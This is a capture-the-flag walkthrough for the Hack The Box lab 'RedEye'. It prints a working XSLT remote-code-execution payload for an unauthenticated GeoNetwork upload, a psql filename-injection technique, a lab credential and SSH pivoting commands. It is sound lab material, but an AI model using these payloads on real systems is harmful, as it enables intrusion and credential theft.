# Hack The Box: RedEye

## Overview

**Target:** `10.129.228.56` (GN01)  
**Domain:** `airways.htb` — DC01 `192.168.100.1`, WKSTN01 `192.168.100.3`, GN01 `192.168.100.2`  
**Starting point:** nothing (unauthenticated)

RedEye is a Debian 13 host that runs GeoNetwork 4.4.11 and Rocket.Chat 8.8 next to a small raster-ingest pipeline, and it is the only door into `192.168.100.0/24`. The way in is an unauthenticated upload in GeoNetwork; an ingest pipeline and an SSH account then lead into the internal network:

1. Unauthenticated formatter upload in GeoNetwork → XSLT with Java extension calls → command execution as `geonetwork`.
2. Filename injection into `raster2pgsql … | psql` in the raster-ingest unit → command execution as `gisops` → `gabby.t` in `/etc/airport-gis/notify.env`, valid on the domain too.
3. SSH forwarding with that account (nologin shell, but keys still authenticate) → SOCKS and port forwards into the internal network.

## 1. Enumeration

A full TCP scan shows four ports:

```text
22/tcp    ssh
80/tcp    http      nginx
443/tcp   https     nginx
3000/tcp  Rocket.Chat
```

nginx routes by `Host` header. `geo.airways.htb` serves GeoNetwork 4.4.11 under `/geonetwork`, `chat.airways.htb` serves Rocket.Chat 8.8 on port 3000 and `sts.airways.htb` is the AD FS endpoint for the domain (one relying party: Rocket.Chat). GeoNetwork's own Jetty listener only exists on `127.0.0.1:8080`.

Public record IDs come from `/geonetwork/srv/api/sitemap`; `GET /geonetwork/srv/api/info` hands every anonymous client the cookies used below.

A fresh instance takes about four minutes after boot before nginx stops answering with its "Starting up…" placeholder page (HTTP 502) and forwards to GeoNetwork.

## 2. GeoNetwork: unauthenticated formatter upload

GeoNetwork lets an administrator install "formatters", XSLT bundles that render a metadata record. The upload endpoint is `FormatterAdminApi.addFormatter`:

```java
@RequestMapping(
    method = RequestMethod.POST,
    value = "/{portal}/api/formatters",
    produces = {MediaType.APPLICATION_JSON_VALUE})
@ResponseBody
@ResponseStatus(value = HttpStatus.CREATED)
public void addFormatter(@RequestParam("file") MultipartFile[] file) throws Exception {
```

Every other method in that class carries `@PreAuthorize("hasAuthority('UserAdmin')")`. This one does not, so the only gate is Spring Security's CSRF filter, which is satisfied by echoing the anonymous `XSRF-TOKEN` cookie in an `X-XSRF-TOKEN` header.

Two request details are not obvious and cost a lot of time:

- The handler declares `produces = application/json`. Without `Accept: application/json` Spring does not select the mapping, the request falls through to the legacy Jeeves dispatcher and the answer is a misleading `ServiceNotFoundEx: Service not found`.
- The request needs `Host: geo.airways.htb`, otherwise nginx does not route to GeoNetwork.

A formatter is a zip with a `view.xsl` at its root. Rendering it, `GET /geonetwork/srv/api/records/<uuid>/formatters/<name>?…`, compiles that stylesheet with Saxon-B 9.1.0.8 (XSLT 2.0) and passes the request parameters as stylesheet parameters. Saxon-B still allows reflexive Java extension functions, `xsl:result-document` with `file:` URIs and `unparsed-text()`, which is everything needed for command execution as the `geonetwork` user:

```xml
<xsl:stylesheet version="2.0"
  xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:rt="java:java.lang.Runtime"
  xmlns:pr="java:java.lang.Process"
  exclude-result-prefixes="rt pr">
  <xsl:output method="text"/>
  <!-- c = shell script body, f = unique id used for the temp file names -->
  <xsl:param name="c"/>
  <xsl:param name="f">0</xsl:param>
  <xsl:template match="/">
    <xsl:result-document href="file:///tmp/{concat('run-', $f, '.sh')}" method="text">
      <xsl:value-of select="concat('exec &gt; /var/lib/geonetwork/data/resources/htmlcache/', $f, '.txt 2&gt;&amp;1')"/>
      <xsl:text>&#10;</xsl:text>
      <xsl:value-of select="$c"/>
    </xsl:result-document>
    <xsl:variable name="p" select="rt:exec(rt:getRuntime(), concat('/bin/sh /tmp/run-', $f, '.sh'))"/>
    <xsl:value-of select="pr:waitFor($p)"/>
    <xsl:value-of select="unparsed-text(concat('file:///var/lib/geonetwork/data/resources/htmlcache/', $f, '.txt'))"/>
  </xsl:template>
</xsl:stylesheet>
```

The script is written to a file first because `Runtime.exec` takes a single string; `pr:waitFor` blocks until it finishes and returns its exit code, and `unparsed-text` returns the captured output. The response is therefore `<exit code><output>` in a single request.

```bash
$ python3 gn.py 'id; hostname'
uid=999(geonetwork) gid=989(geonetwork) groups=989(geonetwork)
GN01
```

GN01 listens on more services than it exposes: PostgreSQL and MongoDB on loopback, GeoNetwork on `127.0.0.1:8080`, Rocket.Chat on `:3000` and, on all interfaces, `*:41785` (section 6).

## 3. `geonetwork` → `gisops`: raster-ingest filename injection

A systemd path unit watches a spool directory that `geonetwork` can write to:

```text
PathExistsGlob=/srv/gis/spool/incoming/*.tif      → aodb-ingest.service
User=gisops, PrivateNetwork=yes, ExecStart=/usr/local/bin/aodb-ingest.sh
drwxrws--- geonetwork gisops /srv/gis/spool/incoming
```

The ingest script loads each raster into PostgreSQL:

```bash
layer=$(basename "${src%.*}")
if raster2pgsql -s 4326 -d -I -C -F -t 256x256 "$src" "gis.${layer}" \
     | psql -q -d "geonetwork_db" -U "gis_etl"; then
```

`raster2pgsql` puts the table name inside double quotes but never escapes a quote that is already in it. A file named `z"; \! id; # .tif` turns the first statement into:

```sql
DROP TABLE IF EXISTS "gis.z"; \! id; # .tif" CASCADE;
```

`psql` reads that from standard input and executes `\!` as a client-side meta-command. The client process is the ingest service, so the command runs as `gisops`.

Five constraints had to be solved one at a time:

1. **No `/` in a file name.** The injected command rebuilds the separator at runtime from the first character of the working directory: `d=$(pwd|cut -c1)`.
2. **It must be a real raster.** `raster2pgsql` prints nothing for anything else, so the injection never reaches `psql`. `mk_tiff.py` builds a valid 1×1 8-bit GeoTIFF (231 bytes).
3. **Lowercase only.** `raster2pgsql` lower-cases the table name, so `$PATH` and `$PWD` come out empty; only lower-case variable names and `pwd` survive.
4. **It runs five times.** The table name appears on five lines of the `raster2pgsql` stream; a `.done` marker makes only the first run do the work.
5. **No shared `/tmp`, no network.** `geonetwork.service` has `PrivateTmp=yes`, and the ingest unit has `PrivateNetwork=yes`. The hand-off goes through `/dev/shm/gx`, a directory owned by `geonetwork` (the parent is sticky), and results come back as files.

As `gisops`, the group-readable credential file for the chat notifier is in reach:

```text
$ cat /etc/airport-gis/notify.env          # -rw-r----- root gisops
RC_URL=https://chat.airways.htb
RC_CHANNEL=ops-aim
RC_ONCALL_GROUP=aim-oncall
RC_USER=gabby.t
RC_PASS=behKRZudaZ0!
```

The comment above it says a real service account was never approved, so a person's account is used instead. `gabby.t / behKRZudaZ0!` binds to the domain over LDAPS. Both are baked into the image, so this step is not needed again after a reset.

## 4. Tunnel into `192.168.100.0/24`

GN01 resolves and reaches the domain (DC01 `.1`, WKSTN01 `.3`). `geonetwork` has `/usr/sbin/nologin`, so there is no shell, but public-key authentication and connection forwarding still work. A key added to `/opt/geonetwork/.ssh/authorized_keys` gives a tunnel in a reconnect loop:

```bash
ssh -i keys/redeye_gn01 -N geonetwork@10.129.228.56 \
  -D 127.0.0.1:1080 \
  -L 127.0.0.1:1636:192.168.100.1:636  -L 127.0.0.1:1389:192.168.100.1:389 \
  -L 127.0.0.1:13389:192.168.100.1:3389 -L 127.0.0.1:13390:192.168.100.3:3389
```

`pivot.py` replaces `socket.socket` with a SOCKS socket (`pysocks`), so impacket, `ldap3` and certipy all use the tunnel without further changes. Internal names do not resolve on the attacking host, so every client takes an IP plus the NetBIOS/DNS name separately (`SMBConnection(remoteHost=ip, remoteName=name)`), and impacket's default timeouts are too short for the VPN: pass 30–40 seconds.

